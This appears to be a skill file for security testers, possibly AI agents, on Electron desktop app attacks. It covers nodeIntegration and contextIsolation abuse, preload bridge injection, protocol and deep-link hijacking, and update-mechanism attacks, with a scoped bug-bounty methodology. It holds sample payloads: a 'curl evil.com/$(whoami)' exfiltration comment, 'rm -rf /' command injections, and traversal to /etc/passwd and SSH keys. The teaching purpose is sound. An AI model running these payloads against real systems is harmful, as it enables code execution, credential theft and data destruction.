---
name: electron-desktop-security
aliases: ["electron-desktop-security"]
category: vulnerabilities
description: Electron and desktop app security testing — nodeIntegration bypass, contextIsolation escape, preload script injection, custom protocol hijacking, and ASAR extraction/repackaging
depends_on: []
---

# Electron & Desktop App Security

Electron apps ship a full Node.js runtime inside a Chromium browser. The attack surface combines web vulnerabilities (XSS, navigation, injection) with native OS capabilities (file system, processes, shell commands). A single XSS in an Electron app can become arbitrary code execution on the host OS.

## The Electron Threat Model

```
┌──────────────────────────────────────────────┐
│ Main Process (Node.js)                       │
│ - Full Node.js APIs (fs, child_process, etc.)│
│ - Window management                          │
│ - Native OS integration                      │
│ - NO DOM access                              │
├──────────────────────────────────────────────┤
│ Renderer Process (Chromium)                  │
│ - Web APIs (DOM, fetch, WebSocket)           │
│ - May have Node.js access (nodeIntegration)  │
│ - May have preload bridge to Node.js         │
│ - DISPLAYS user content                      │
├──────────────────────────────────────────────┤
│ Preload Script                               │
│ - Runs before web content loads              │
│ - Bridges renderer ↔ main process            │
│ - Exposes limited API to renderer            │
└──────────────────────────────────────────────┘
```

## Discovery

### Identifying Electron Apps

**File system indicators**:
```
Windows:  %LOCALAPPDATA%\{app}\app-{version}\resources\app.asar
macOS:    /Applications/{App}.app/Contents/Resources/app.asar
Linux:    /opt/{app}/resources/app.asar
          /usr/share/{app}/resources/app.asar
```

**Process indicators**:
```
$ ps aux | grep -i electron
$ ls -la /proc/{pid}/exe  # → points to electron binary
```

**Network indicators**:
- App opens localhost port for devtools debugging (often 9222, 9229, 8315)
- WebSocket connections to localhost

**User agent**:
```
Mozilla/5.0 ... Electron/{version} ...
```

### Extracting Source Code

ASAR (Atom Shell Archive) archives contain the app's JavaScript:
```bash
# Extract ASAR archive
npx @electron/asar extract app.asar extracted/

# List contents without extracting
npx @electron/asar list app.asar

# Some apps use native-compiled modules — check for .node files
find extracted/ -name "*.node"
```

### Configuration Audit

Key files to examine:
```
app.asar/package.json      # Dependencies, main entry, scripts
app.asar/main.js            # Main process code
app.asar/preload.js         # Preload bridge (MOST IMPORTANT)
app.asar/renderer/          # Renderer code
app.asar/node_modules/     # Dependency versions (check for known vulns)
```

## Vulnerability Classes

### 1. nodeIntegration Bypass

`nodeIntegration: true` in the renderer gives web pages direct Node.js access:
```javascript
// main.js — VULNERABLE
new BrowserWindow({
    webPreferences: {
        nodeIntegration: true,
        contextIsolation: false
    }
});
```

If XSS is found in the renderer:
```html
<script>
    // Full Node.js access from XSS
    const { execSync } = require('child_process');
    execSync('calc');  // or 'curl evil.com/$(whoami)'
</script>
```

**Legacy activation**: Even with `nodeIntegration: false`, Node.js might be available:
```html
<script>
    // Preload may have leaked require
    if (typeof require !== 'undefined') {
        require('child_process').exec('id');
    }
    // Check for process global
    if (typeof process !== 'undefined') {
        process.mainModule.require('child_process').exec('id');
    }
</script>
```

### 2. contextIsolation Escape

`contextIsolation` separates preload scripts from web content. If disabled:

```javascript
// main.js — VULNERABLE
webPreferences: {
    nodeIntegration: false,
    contextIsolation: false  // Preload globals accessible from page
}
```

The web page can access preload's `require()` or any exposed functions:
```html
<script>
    // Access preload's global scope
    window.require('child_process').exec('id');
</script>
```

**Prototype pollution to escape contextIsolation**:
```html
<script>
    // If preload uses an object that inherits from Object.prototype
    Object.prototype.shell = true;
    // Now if preload does: if (options.shell) { ... }
    // It matches the polluted prototype
</script>
```

### 3. Preload Script Injection

Preload scripts expose a bridge from renderer to main process. Vulnerable bridges:

**Overly permissive bridge**:
```javascript
// preload.js — VULNERABLE
const { contextBridge, ipcRenderer } = require('electron');

contextBridge.exposeInMainWorld('api', {
    // Exposes ALL ipcRenderer channels — attacker can invoke any main process handler
    send: (channel, ...args) => ipcRenderer.send(channel, ...args),
    invoke: (channel, ...args) => ipcRenderer.invoke(channel, ...args),
    on: (channel, callback) => ipcRenderer.on(channel, callback)
});
```

**Safe bridge pattern**:
```javascript
// preload.js — SAFE (explicit allowlist)
contextBridge.exposeInMainWorld('api', {
    getData: () => ipcRenderer.invoke('get-data'),
    saveData: (data) => {
        if (typeof data !== 'string') throw new Error('Invalid');
        ipcRenderer.send('save-data', data);
    }
    // Only exposes named, validated functions
});
```

**Bridge argument injection**:
```html
<script>
    // Even with allowlisted channels, arguments may be injectable
    window.api.saveData('../../../etc/passwd');  // Path traversal
    window.api.openFile('"; rm -rf / #');        // Command injection in main process handler
</script>
```

### 4. Custom Protocol Hijacking

Electron apps can register custom protocols:
```javascript
// main.js
protocol.registerFileProtocol('app', (request, callback) => {
    const url = request.url.substr('app://'.length);
    callback({ path: path.normalize(`${__dirname}/${url}`) });
});
```

**Protocol handler vulnerabilities**:
```html
<!-- Path traversal via custom protocol -->
<a href="app://../../../etc/passwd">Click me</a>
<iframe src="app://../../../Users/user/.ssh/id_rsa"></iframe>

<!-- Protocol handler code injection -->
<a href="app://file; rm -rf / #">Click</a>
<!-- If the URL is passed to shell without sanitization -->
```

### 5. WebView / BrowserView Exploitation

Electron's `<webview>` tag has its own set of Node.js attributes:
```html
<!-- VULNERABLE webview with nodeintegration -->
<webview src="https://attacker.com" nodeintegration></webview>
<!-- The attacker's page gets full Node.js access -->

<!-- VULNERABLE: preload from remote URL -->
<webview src="https://attacker.com" preload="file:///app/preload.js"></webview>
<!-- Attacker's page runs with the app's preload bridge -->
```

### 6. DevTools / Debugging Exposure

**Remote debugging port**:
```bash
# Check if debugging port is open
$ curl http://localhost:9222/json
# If accessible, full control of the Electron renderer
```

**Debug mode in production**:
```javascript
// main.js — debugging left enabled in production build
mainWindow.webContents.openDevTools();
// Or: --remote-debugging-port=9222 flag passed
```

### 7. Update Mechanism Attacks

Electron apps using auto-update:

**Update URL hijacking**:
```javascript
// If update URL is HTTP (not HTTPS) or configurable:
autoUpdater.setFeedURL({
    url: 'http://updates.app.com/update.json'  // HTTP → MITM
});
```

**Update manifest forgery**:
Serve a malicious update manifest pointing to a compromised app version.

### 8. Deep Link / Protocol Handler

Electron apps can register as default protocol handlers:
```javascript
app.setAsDefaultProtocolClient('myapp');
```

**Protocol handler argument injection**:
```
myapp://open?file=../../../etc/passwd
myapp://command?action=exec&cmd=calc
```

## Testing Methodology

### Phase 1: Static Analysis

1. Extract ASAR and locate main.js, preload.js, package.json
2. Check `webPreferences` in every `BrowserWindow` creation
3. Map all `ipcMain.handle()` and `ipcMain.on()` handlers
4. Map all `contextBridge.exposeInMainWorld()` APIs
5. Check for custom protocols, deep links, update URLs
6. Check dependency versions for known Electron/CVE vulnerabilities

### Phase 2: Dynamic Testing — Renderer

1. Find XSS or HTML injection in the renderer
2. Test `require()` availability from renderer context
3. Test `process` global and prototype chain
4. Enumerate `window.api.*` bridge functions
5. Test each bridge function with injection payloads
6. Test `<webview>` tags for nodeintegration/preload attributes

### Phase 3: Dynamic Testing — Main Process

1. Test each `ipcMain` handler for argument injection
2. If `shell.openExternal()` is used, test URL schemes
3. Test custom protocol handler for path traversal
4. Test file open/save dialogs for path injection
5. Test update mechanism (check HTTP vs HTTPS, signature verification)

### Phase 4: OS-Level Testing

1. Check file permissions on app directory
2. Check for writable ASAR or app files
3. Test if app runs with elevated privileges (sudo, admin)
4. Check for exposed IPC sockets or named pipes

## Validation

- **nodeIntegration confirmed**: `require('child_process')` executes from renderer XSS
- **contextIsolation escape**: Web page accesses preload-only globals
- **Bridge abuse**: Bridge function called with attacker-controlled arguments causes unintended main process action
- **Protocol handler exploit**: Path traversal or code execution via custom protocol URL
- **Update hijack**: Unsigned or HTTP update mechanism intercepted

## Impact

- Arbitrary code execution on user's OS
- Local file read/write (credentials, SSH keys, browser data)
- Privilege escalation (if app runs as admin/sudo)
- Persistence via update mechanism compromise
- Cross-app data theft (access to other apps' data directories)

## Pro Tips

1. The preload script is the single most important file — it's the bridge and the gate
2. `contextIsolation: true` is NOT sufficient alone — the preload bridge can still be abused
3. ASAR extraction is trivial — treat all Electron app code as source-available
4. Remote content loaded in BrowserWindow with `nodeIntegration: true` is the nightmare scenario — attacker's page + Node.js = RCE
5. `shell.openExternal(url)` without validating the URL scheme is SSH/command execution in some configurations
6. Test custom protocol handlers with fuzzed URLs — they're rarely security-tested
7. The update mechanism is the highest-value target — compromise updates, compromise all users
8. Electron version matters enormously — each major version changes the security defaults (Electron 5: nodeIntegration default=false; Electron 12: contextIsolation default=true; Electron 28: sandbox default=true)

## Protocol-Handler Desktop Translation

Sections 4 and 8 above cover the handler itself (custom-protocol path traversal,
argument injection, `shell.openExternal()` scheme checks). This section covers the
finding around the handler: a URI scheme is OS dispatch, and the browser's
application-launch prompt is why programmes price web-only handler injection Low.
That pricing belongs to the browser client, not the input. The same stored link
often renders in a desktop, Electron, or WebView2 companion that launches without
asking. Source skill: `hunt-protocol-handler-desktop` (bb-mindsets); registries,
wrapper defaults, and payout norms there are per-build facts, never constants.

**Gate Zero (step 0, kept from the source skill):** written scope covering the web
surface **and each companion client** to be tested. Web-only scope fails this gate —
stop and get the client added in writing. Plant links only in owned
accounts/documents; run launch proofs only on an owned lab profile/machine. Never
fire a command- or connect-class handler at a third party.

### Link-input classification (before payload work)

Probe every link/URL input with a benign non-web scheme and classify the result:

- **Dead** — not clickable: an allowlist exists. Record it; do not payload.
- **Stripped/downgraded** — partial allowlist: fuzz for missed schemes before
  escalating.
- **Fully clickable as typed** — arbitrary protocol injection: escalate to the
  inventory and translation proof below.

Clickable does not equal execution: with no demonstrated per-client launch there is
no finding, and a calculator-pop proves launch, not compromise.

### Handler inventory, tiered by consequence

Inventory the handlers registered on the lab profile, tiered by consequence:
**launch**, **file-delivery**, or **command/connect**. Tier from a realistic victim
profile, not a stripped lab rig alone — the victim's installed set is the payload
library, and a bare rig understates the typical tier.

### Client-sync mapping

Map where the stored link renders — web, desktop, chat, documents, AI output — and
each client's launch policy: prompt versus silent, including delayed auto-open.
Stored links that sync web-to-desktop and open silently (or after a delay) are the
translation seam; which stored field reaches which client is the question.

### Wrapper-sink audit

Check whether stored links reach external-open/navigation handlers in the Electron,
WebView2, or native wrapper. Untrusted input at those sinks is documented
arbitrary-command territory, and wrapper teams routinely miss the framework
guidance. This complements, and does not repeat, the `shell.openExternal()` scheme
test in Phase 3 above.

### Same-payload translation proof

One payload, both clients: the browser prompt is the negative control, the desktop
launch on your owned profile/listener is the impact. Use the least harmful handler
that proves the tier and stop at listener evidence. Per-client pricing must be
demonstrated this way (browser prompt beside desktop launch, same payload); without
the companion leg, expect the web Low rating to stand.

### Reporting, retest discipline, and artefacts

Price clients separately in the report. Recommend a scheme allowlist plus
wrapper-sink discipline (blocklists decay as new handlers ship), and retest the
same input after every patch — incomplete allowlist fixes are findings themselves;
a patch leaving sibling schemes clickable is still open. Pin client/OS versions on
every artefact and re-derive the registry, prompt policies, and wrapper defaults
per engagement and build. Produce `link-inputs.md`, `classification.md`,
`handler-inventory.md`, `client-sync-map.md`, `wrapper-sinks.md`,
`translation-proof.md` (same payload, both clients, pinned builds), and
`report-draft.md` with per-client pricing. If every input is dead/stripped with no
fuzzable gap, or every in-scope client prompts, record the negatives and close as a
hardening note at most — never inflate a launch prompt into remote code execution.
